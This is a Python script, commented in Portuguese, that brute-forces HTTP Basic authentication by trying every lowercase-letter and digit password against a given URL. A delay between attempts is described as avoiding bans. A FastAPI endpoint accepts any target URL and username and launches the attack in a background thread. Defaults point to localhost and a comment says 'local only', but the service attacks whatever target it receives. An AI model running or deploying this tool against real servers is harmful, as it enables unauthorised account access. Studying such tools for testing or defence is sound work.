import requests
import base64
import string
from itertools import product
import time

import threading

from fastapi import FastAPI
from pydantic import BaseModel

# Configurações
#URL = "http://localhost:8080/"  # URL do servidor protegido
#USERNAME = "root"
CHARSET = string.ascii_lowercase + string.digits
PASSWORD_LENGTH = 1  # Altere conforme necessário

# Gera o cabeçalho Authorization manualmente
def gerar_auth_header(username, password):
    credenciais = f"{username}:{password}"
    credenciais_bytes = credenciais.encode("utf-8")
    credenciais_base64 = base64.b64encode(credenciais_bytes).decode("utf-8")
    return {"Authorization": f"Basic {credenciais_base64}"}

# Brute-force local apenas
def brute_force(USERNAME:str="root", URL:str="http://localhost:8080/"):
    """
    USERNAME: recebe o nome do utilizador
    URL: url de ataque
    """


    for combo in product(CHARSET, repeat=PASSWORD_LENGTH):
        guess = ''.join(combo)
        headers = gerar_auth_header(USERNAME, guess)
        print(f"[TRYING] {guess}")

        try:
            response = requests.get(URL, headers=headers)
            if response.status_code == 200:
                print(f"[SUCCESS] Password correta encontrada: {guess}")
                return guess
        except Exception as e:
            print(f"[ERROR] Falha na requisição: {e}")

        time.sleep(0.1)  # Evita banimento
    print("[FAILED] Nenhuma senha encontrada.")
    return None


#if __name__ == "__main__":
    #brute_force()
class Target(BaseModel):
    url: str
    name: str


app = FastAPI()


@app.post("/target/")
async def create_item(target: Target):
    print("received url for atacking :", target)    

    url = target.url
    name = target.name

    thread = threading.Thread(target=brute_force, args=(name, url))
    thread.start()

    #brute_force(name, url)

    return {"status": "ataque iniciado", "url": target.url, "user": target.name}
""" 
    thread = threading.Thread(target=brute_force, args=(target.name, target.url))
    thread.start()
    return {"status": "ataque_iniciado", "url": target.url, "user": target.name} """